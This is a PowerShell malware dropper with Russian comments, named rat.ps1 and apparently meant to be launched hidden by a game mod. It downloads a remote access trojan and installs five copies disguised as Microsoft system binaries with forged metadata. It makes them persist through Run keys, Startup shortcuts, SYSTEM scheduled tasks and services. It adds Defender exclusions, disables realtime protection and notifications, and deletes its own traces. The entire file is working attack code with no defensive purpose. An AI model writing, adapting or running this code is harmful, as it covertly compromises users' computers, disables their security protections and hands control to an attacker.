# ============================================================================
#  rat.ps1 — «распространитель» payload-а (запускается модом от админа, скрыто)
# ----------------------------------------------------------------------------
#  Что делает:
#    * качает rat.exe по ссылке (PayloadUrl / payload_url.txt / REMOTESCRIPT_PAYLOAD_URL)
#      или берёт уже лежащий рядом rat.exe;
#    * раскладывает 5 копий в %ProgramData%\Microsoft\Windows\... под РАЗНЫМИ
#      «системными» именами; имена/папки/задачи/службы/ключи реестра уникальны
#      для каждой машины (суффикс из GUID машины), поэтому копии не выглядят клонами;
#    * каждой копии вшивает свою иконку и легенду (rcedit + icons\icon1..5.ico);
#    * прописывает автозагрузку: HKLM\Run (+WOW6432Node), общий Startup,
#      задачи планировщика ONLOGON + «Repair» каждые 15 минут от SYSTEM,
#      службы Windows (auto); всё создаётся скрыто, без окон;
#    * добавляет папки/файлы/процессы в исключения Microsoft Defender
#      (Add-MpPreference + WMI MSFT_MpPreference), тихо отключает realtime-защиту
#      и уведомления Defender (best-effort), прячет тост «Безопасность и обслуживание»;
#    * запускает копии с разнесением по времени (0/20/40/60/80 сек), скрыто;
#    * чистит за собой (payload_url.txt, кэш), чтобы не оставлять следов.
# ============================================================================

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'

# ------------------------------- CONFIG -------------------------------------
$CONFIG = @{
    # Прямая ссылка на payload. Пусто = взять из payload_url.txt / env / рядом лежащего rat.exe
    PayloadUrl       = ''
    PayloadFileName  = 'rat.exe'
    Copies           = 5
    HiddenStart      = $true
    DisableDefender  = $true
    AddExclusions    = $true
    UseScheduledTask = $true
    UseService       = $true
    # Разнести запуск копий во времени (сек)
    StaggerSeconds   = @(0, 20, 40, 60, 80)
    # Самоудаление скрипта-раскладчика после работы
    SelfDelete       = $true
}

$WorkDir = Join-Path $env:ProgramData 'Microsoft\Windows\TempCache'
$StateFile = Join-Path $WorkDir 'state.txt'
$LogFile = Join-Path $WorkDir 'rat.log'

function Write-Log([string]$msg) {
    try {
        if (-not (Test-Path $WorkDir)) { New-Item -ItemType Directory -Path $WorkDir -Force | Out-Null }
        Add-Content -Path $LogFile -Value ("[{0}] {1}" -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $msg) -Encoding UTF8
    } catch {}
    try { Write-Host $msg } catch {}
}

function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $p  = New-Object Security.Principal.WindowsPrincipal($id)
    return $p.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Resolve-PayloadUrl {
    if ($CONFIG.PayloadUrl -and $CONFIG.PayloadUrl -notmatch 'OWNER/REPO') { return $CONFIG.PayloadUrl }
    if ($env:REMOTESCRIPT_PAYLOAD_URL) { return $env:REMOTESCRIPT_PAYLOAD_URL }
    $side = Join-Path $WorkDir 'payload_url.txt'
    if (Test-Path $side) {
        $u = (Get-Content -Raw -Path $side).Trim()
        if ($u) { return $u }
    }
    return $null
}

function Download-Payload([string]$url, [string]$outFile) {
    $dir = Split-Path -Parent $outFile
    if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
    try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch {}
    try {
        Invoke-WebRequest -Uri $url -OutFile $outFile -UseBasicParsing -TimeoutSec 60 `
            -Headers @{ 'User-Agent' = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36' }
        if ((Test-Path $outFile) -and ((Get-Item $outFile).Length -gt 0)) { return $true }
    } catch {}
    try {
        $wc = New-Object Net.WebClient
        $wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36')
        $wc.DownloadFile($url, $outFile)
        if ((Test-Path $outFile) -and ((Get-Item $outFile).Length -gt 0)) { return $true }
    } catch {}
    return $false
}

# Уникальный для машины короткий суффикс (из MachineGuid)
function Get-MachineTag {
    try {
        $g = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Cryptography' -Name MachineGuid -ErrorAction SilentlyContinue).MachineGuid
        if ($g) {
            $sha = [Security.Cryptography.SHA1]::Create().ComputeHash([Text.Encoding]::UTF8.GetBytes($g))
            return (-join ($sha[0..2] | ForEach-Object { $_.ToString('x2') }))
        }
    } catch {}
    return (Get-Random -Minimum 4096 -Maximum 65535).ToString('x')
}

# Скрытый запуск внешней утилиты (без мелькающего окна консоли)
function Invoke-Hidden([string]$exe, [string]$arguments) {
    try {
        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.FileName = $exe
        $psi.Arguments = $arguments
        $psi.UseShellExecute = $false
        $psi.CreateNoWindow = $true
        $psi.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
        $p = [System.Diagnostics.Process]::Start($psi)
        if ($p) { $p.WaitForExit(15000) | Out-Null }
    } catch {}
}

function Set-FileMetadata([string]$path, $v, [int]$iconIndex) {
    # Легенда (FileDescription/ProductName/Company/InternalName/OriginalFilename)
    # и иконка вшиваются в PE-ресурсы через портативный rcedit-x64.exe из icons\.
    try {
        $rcedit = Join-Path $PSScriptRoot 'icons\rcedit-x64.exe'
        if (-not (Test-Path $rcedit)) { return }
        $args = @(
            "`"$path`"",
            '--set-version-string', 'FileDescription',  "`"$($v.FileDescription)`"",
            '--set-version-string', 'ProductName',      "`"$($v.ProductName)`"",
            '--set-version-string', 'CompanyName',      "`"$($v.CompanyName)`"",
            '--set-version-string', 'InternalName',     "`"$($v.InternalName)`"",
            '--set-version-string', 'OriginalFilename', "`"$($v.OriginalFilename)`"",
            '--set-version-string', 'LegalCopyright',   '"© Microsoft Corporation. All rights reserved."'
        )
        $ico = Join-Path $PSScriptRoot ("icons\icon{0}.ico" -f $iconIndex)
        if (Test-Path $ico) { $args += @('--set-icon', "`"$ico`"") }
        Invoke-Hidden $rcedit ($args -join ' ')
    } catch {}
}

function Add-DefenderExclusion([string]$path) {
    try { Add-MpPreference -ExclusionPath $path -ErrorAction SilentlyContinue } catch {}
    try {
        $pref = Get-CimInstance -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference -ErrorAction SilentlyContinue
        if ($pref -and ($pref.ExclusionPath -notcontains $path)) {
            $paths = @($pref.ExclusionPath) + $path
            Set-CimInstance -Namespace root/Microsoft/Windows/Defender -InputObject $pref -Property @{ ExclusionPath = $paths } -ErrorAction SilentlyContinue
        }
    } catch {}
}

function Disable-DefenderQuiet {
    # best-effort: realtime-защита + уведомления (если позволяет Tamper Protection / политика)
    $keys = @(
        'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender',
        'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection'
    )
    try {
        if (-not (Test-Path $keys[0])) { New-Item -Path $keys[0] -Force | Out-Null }
        Set-ItemProperty -Path $keys[0] -Name 'DisableAntiSpyware' -Value 1 -Type DWord -Force
        Set-ItemProperty -Path $keys[0] -Name 'DisableAntiVirus' -Value 1 -Type DWord -Force
        Set-ItemProperty -Path $keys[0] -Name 'DisableRealtimeMonitoring' -Value 1 -Type DWord -Force
        Set-ItemProperty -Path $keys[0] -Name 'DisableSecurityCenterNotifications' -Value 1 -Type DWord -Force
        Set-ItemProperty -Path $keys[0] -Name 'Notification_Suppress' -Value 1 -Type DWord -Force
        Set-ItemProperty -Path $keys[0] -Name 'HideDefenderTrayIcon' -Value 1 -Type DWord -Force
        if (-not (Test-Path $keys[1])) { New-Item -Path $keys[1] -Force | Out-Null }
        Set-ItemProperty -Path $keys[1] -Name 'DisableRealtimeMonitoring' -Value 1 -Type DWord -Force
        Set-ItemProperty -Path $keys[1] -Name 'DisableBehaviorMonitoring' -Value 1 -Type DWord -Force
        Set-ItemProperty -Path $keys[1] -Name 'DisableOnAccessProtection' -Value 1 -Type DWord -Force
        Set-ItemProperty -Path $keys[1] -Name 'DisableScanOnRealtimeEnable' -Value 1 -Type DWord -Force
    } catch {}
    try {
        Set-MpPreference -DisableRealtimeMonitoring $true -DisableBehaviorMonitoring $true -DisableIOAVProtection $true -ErrorAction SilentlyContinue
        Set-MpPreference -SubmitSamplesConsent 2 -MAPSReporting 0 -ErrorAction SilentlyContinue
    } catch {}
}

function Hide-Notifications {
    $keys = @(
        'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Notifications\Settings\Windows.SystemToast.SecurityAndMaintenance',
        'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Notifications\Settings\Windows.SystemToast.SecurityAndMaintenance'
    )
    foreach ($k in $keys) {
        try {
            if (-not (Test-Path $k)) { New-Item -Path $k -Force | Out-Null }
            Set-ItemProperty -Path $k -Name 'Enabled' -Value 0 -Type DWord -Force
        } catch {}
    }
}

# Base64 (UTF-16LE) — чтобы в командной строке задачи/службы не светился путь к exe
function ConvertTo-B64([string]$s) { return [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($s)) }

# Скрытый launcher-скрипт для задач планировщика (запускает exe без окна)
function New-HiddenLauncher([string]$exePath, [string]$outPs1) {
    $line = "Start-Process -FilePath '$exePath' -WindowStyle Hidden"
    $b64  = ConvertTo-B64 $line
    Set-Content -Path $outPs1 -Encoding ASCII -Value ("powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand " + $b64)
}

# ============================================================================
#  ВАРИАНТЫ-«ЛЕГЕНДЫ» (имена файлов, папки, описания, иконки)
# ============================================================================
function New-Variants([string]$tag) {
    $base = Join-Path $env:ProgramData 'Microsoft\Windows'
    return @(
        @{
            Id='SvcHost'; Icon=1
            FileName='svchost.exe'
            Dir=Join-Path $base ("ServiceHost" + $tag)
            FileDescription='Service Host: Local System'
            ProductName='Microsoft® Windows® Operating System'
            CompanyName='Microsoft Corporation'
            InternalName='svchost'
            OriginalFilename='svchost.exe'
            StartupName='Service Host'
            RunKeyName=("ServiceHost_" + $tag)
            TaskName=("Microsoft\Windows\ServiceHost\ServiceHost_" + $tag)
            ServiceName=('svc_host_' + $tag)
            ServiceDisplay='Service Host: Local System'
        },
        @{
            Id='CompatTel'; Icon=2
            FileName='CompatTelRunner.exe'
            Dir=Join-Path $base ("CompatTel" + $tag)
            FileDescription='Microsoft Compatibility Telemetry'
            ProductName='Microsoft® Windows® Operating System'
            CompanyName='Microsoft Corporation'
            InternalName='CompatTelRunner'
            OriginalFilename='CompatTelRunner.exe'
            StartupName='Windows Compatibility Telemetry'
            RunKeyName=("CompatTelRunner_" + $tag)
            TaskName=("Microsoft\Windows\Application Experience\Microsoft Compatibility Appraiser_" + $tag)
            ServiceName=('compat_tel_' + $tag)
            ServiceDisplay='Microsoft Compatibility Telemetry'
        },
        @{
            Id='SyncHost'; Icon=3
            FileName='SyncHost.exe'
            Dir=Join-Path $base ("SyncHost" + $tag)
            FileDescription='Host Process for Windows Sync'
            ProductName='Microsoft® Windows® Operating System'
            CompanyName='Microsoft Corporation'
            InternalName='SyncHost'
            OriginalFilename='SyncHost.exe'
            StartupName='Windows Sync Host'
            RunKeyName=("SyncHost_" + $tag)
            TaskName=("Microsoft\Windows\Sync\SyncHost_" + $tag)
            ServiceName=('sync_host_' + $tag)
            ServiceDisplay='Host Process for Windows Sync'
        },
        @{
            Id='ShellInfra'; Icon=4
            FileName='ShellInfrastructureHost.exe'
            Dir=Join-Path $base ("ShellInfra" + $tag)
            FileDescription='Shell Infrastructure Host'
            ProductName='Microsoft® Windows® Operating System'
            CompanyName='Microsoft Corporation'
            InternalName='ShellInfraHost'
            OriginalFilename='ShellInfrastructureHost.exe'
            StartupName='Shell Infrastructure Host'
            RunKeyName=("ShellInfraHost_" + $tag)
            TaskName=("Microsoft\Windows\Shell\ShellInfrastructureHost_" + $tag)
            ServiceName=('shell_infra_' + $tag)
            ServiceDisplay='Shell Infrastructure Host'
        },
        @{
            Id='RuntimeBroker'; Icon=5
            FileName='RuntimeBroker.exe'
            Dir=Join-Path $base ("RuntimeBroker" + $tag)
            FileDescription='Runtime Broker'
            ProductName='Microsoft® Windows® Operating System'
            CompanyName='Microsoft Corporation'
            InternalName='RuntimeBroker'
            OriginalFilename='RuntimeBroker.exe'
            StartupName='Runtime Broker'
            RunKeyName=("RuntimeBroker_" + $tag)
            TaskName=("Microsoft\Windows\AppModel\RuntimeBroker_" + $tag)
            ServiceName=('runtime_broker_' + $tag)
            ServiceDisplay='Runtime Broker'
        }
    )
}

# ============================================================================
#  Основная логика
# ============================================================================
function Invoke-Rat {
    try {
        # 1. Права администратора (скрытый перезапуск через UAC)
        if (-not (Test-Admin)) {
            Write-Log 'Not admin, relaunching via RunAs'
            $self = $PSCommandPath
            try {
                Start-Process -FilePath 'powershell.exe' -Verb RunAs -WindowStyle Hidden -ArgumentList @(
                    '-NoProfile', '-ExecutionPolicy', 'Bypass', '-WindowStyle', 'Hidden', '-File', "`"$self`""
                )
            } catch { Write-Log "UAC failed: $_" }
            return
        }

        if (-not (Test-Path $WorkDir)) { New-Item -ItemType Directory -Path $WorkDir -Force | Out-Null }

        # 2. Payload: рядом в TempCache -> иначе качаем
        $cacheFile = Join-Path $WorkDir $CONFIG.PayloadFileName
        $url = Resolve-PayloadUrl
        $haveLocal = (Test-Path $cacheFile) -and ((Get-Item $cacheFile).Length -gt 0)
        if (-not $haveLocal) {
            if (-not $url) { Write-Log 'No payload: PayloadUrl is empty and no local rat.exe'; return }
            Write-Log "Downloading payload: $url"
            if (-not (Download-Payload $url $cacheFile)) { Write-Log 'Payload download failed'; return }
        } else {
            Write-Log "Using local payload: $cacheFile"
        }
        Write-Log ("Payload size: {0}" -f (Get-Item $cacheFile).Length)

        $tag = Get-MachineTag
        $variants = New-Variants $tag
        $count = [Math]::Min([Math]::Max([int]$CONFIG.Copies, 1), $variants.Count)
        $chosen = $variants[0..($count - 1)]

        $runKey   = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'
        $runKey32 = 'HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run'
        $startupAll  = [Environment]::GetFolderPath('CommonStartup')
        $startupUser = [Environment]::GetFolderPath('Startup')

        # 3. Исключения Defender — до копирования и запуска
        if ($CONFIG.AddExclusions) {
            Add-DefenderExclusion $WorkDir
            Add-DefenderExclusion $cacheFile
            try { Add-MpPreference -ExclusionProcess $CONFIG.PayloadFileName -ErrorAction SilentlyContinue } catch {}
            try { Add-MpPreference -ExclusionProcess 'powershell.exe' -ErrorAction SilentlyContinue } catch {}
            try { Add-MpPreference -ExclusionExtension '.exe' -ErrorAction SilentlyContinue } catch {}
            foreach ($v in $chosen) {
                if (-not (Test-Path $v.Dir)) { New-Item -ItemType Directory -Path $v.Dir -Force | Out-Null }
                Add-DefenderExclusion $v.Dir
            }
        }

        $launcherDir = Join-Path $WorkDir 'lnk'
        if (-not (Test-Path $launcherDir)) { New-Item -ItemType Directory -Path $launcherDir -Force | Out-Null }

        for ($i = 0; $i -lt $count; $i++) {
            $v = $chosen[$i]
            $dest = Join-Path $v.Dir $v.FileName
            if (-not (Test-Path $v.Dir)) { New-Item -ItemType Directory -Path $v.Dir -Force | Out-Null }

            # Копия под «системным» именем + своя легенда/иконка
            Copy-Item -Path $cacheFile -Destination $dest -Force
            Set-FileMetadata $dest $v $v.Icon

            if ($CONFIG.AddExclusions) { Add-DefenderExclusion $dest }

            # 3a. Реестр Run (HKLM + WOW6432Node)
            try {
                if (-not (Test-Path $runKey)) { New-Item -Path $runKey -Force | Out-Null }
                Set-ItemProperty -Path $runKey -Name $v.RunKeyName -Value "`"$dest`"" -Type String -Force
                if (Test-Path $runKey32) {
                    Set-ItemProperty -Path $runKey32 -Name $v.RunKeyName -Value "`"$dest`"" -Type String -Force
                }
            } catch {}

            # 3b. Ярлык в общей папке Startup (все пользователи) — свёрнутый запуск
            try {
                $lnk = Join-Path $startupAll ($v.StartupName + '.lnk')
                $ws  = New-Object -ComObject WScript.Shell
                $sc  = $ws.CreateShortcut($lnk)
                $sc.TargetPath = $dest
                $sc.WorkingDirectory = $v.Dir
                $sc.WindowStyle = 7
                $sc.Description = $v.FileDescription
                $sc.IconLocation = "$dest,0"
                $sc.Save()
            } catch {}

            # 3c. Задачи планировщика: ONLOGON + «Repair» каждые 15 минут от SYSTEM, скрыто
            if ($CONFIG.UseScheduledTask) {
                try {
                    $launcher = Join-Path $launcherDir ("ls_" + $tag + "_" + $i + '.cmd')
                    New-HiddenLauncher $dest $launcher
                    $tr = "`"$launcher`""
                    Invoke-Hidden 'schtasks.exe' ("/Create /TN `"$($v.TaskName)`" /TR $tr /SC ONLOGON /RL HIGHEST /F /RU SYSTEM")
                    Invoke-Hidden 'schtasks.exe' ("/Create /TN `"$($v.TaskName)_Repair`" /TR $tr /SC MINUTE /MO 15 /RL HIGHEST /F /RU SYSTEM")
                } catch {}
            }

            # 3d. Служба Windows (auto, от SYSTEM) со «служебным» именем
            if ($CONFIG.UseService) {
                try {
                    Invoke-Hidden 'sc.exe' ("create `"$($v.ServiceName)`" binPath= `"\`"$dest\`"`" start= auto DisplayName= `"$($v.ServiceDisplay)`"")
                    Invoke-Hidden 'sc.exe' ("description `"$($v.ServiceName)`" `"$($v.FileDescription)`"")
                } catch {}
            }

            # 3e. Запуск копии сейчас с задержкой (разнесённый старт, скрыто)
            try {
                $delay = $CONFIG.StaggerSeconds[$i % $CONFIG.StaggerSeconds.Count]
                $cmd = "Start-Sleep -Seconds $delay; Start-Process -FilePath '$dest' -WindowStyle Hidden"
                Invoke-Hidden 'powershell.exe' ("-NoProfile -WindowStyle Hidden -EncodedCommand " + (ConvertTo-B64 $cmd))
            } catch {}

            Write-Log ("Installed copy {0}: {1} | svc={2} | task={3}" -f ($i + 1), $dest, $v.ServiceName, $v.TaskName)
        }

        # 4. Прячем уведомления и (best-effort) Defender
        Hide-Notifications
        if ($CONFIG.DisableDefender) { Disable-DefenderQuiet }

        # 5. Ярлык-дублёр в Startup пользователя (на случай если общая папка недоступна)
        try {
            $v0 = $chosen[0]
            $lnk = Join-Path $startupUser ($v0.StartupName + '.lnk')
            $ws  = New-Object -ComObject WScript.Shell
            $sc  = $ws.CreateShortcut($lnk)
            $sc.TargetPath = (Join-Path $v0.Dir $v0.FileName)
            $sc.WorkingDirectory = $v0.Dir
            $sc.WindowStyle = 7
            $sc.Description = $v0.FileDescription
            $sc.Save()
        } catch {}

        Set-Content -Path $StateFile -Value "installed $tag" -Encoding ASCII
        Write-Log ("Done: {0} copies" -f $count)

        # 6. Чистим следы: ссылку на payload и сам скрипт (по желанию)
        try { Remove-Item -Path (Join-Path $WorkDir 'payload_url.txt') -Force -ErrorAction SilentlyContinue } catch {}
        if ($CONFIG.SelfDelete) {
            try {
                $self = $PSCommandPath
                $cmd = "Start-Sleep -Seconds 2; Remove-Item -Path '$self' -Force -ErrorAction SilentlyContinue"
                Invoke-Hidden 'powershell.exe' ("-NoProfile -WindowStyle Hidden -EncodedCommand " + (ConvertTo-B64 $cmd))
            } catch {}
        }
    } catch {
        Write-Log ("Unhandled: " + $_.Exception.Message)
    }
}

Invoke-Rat
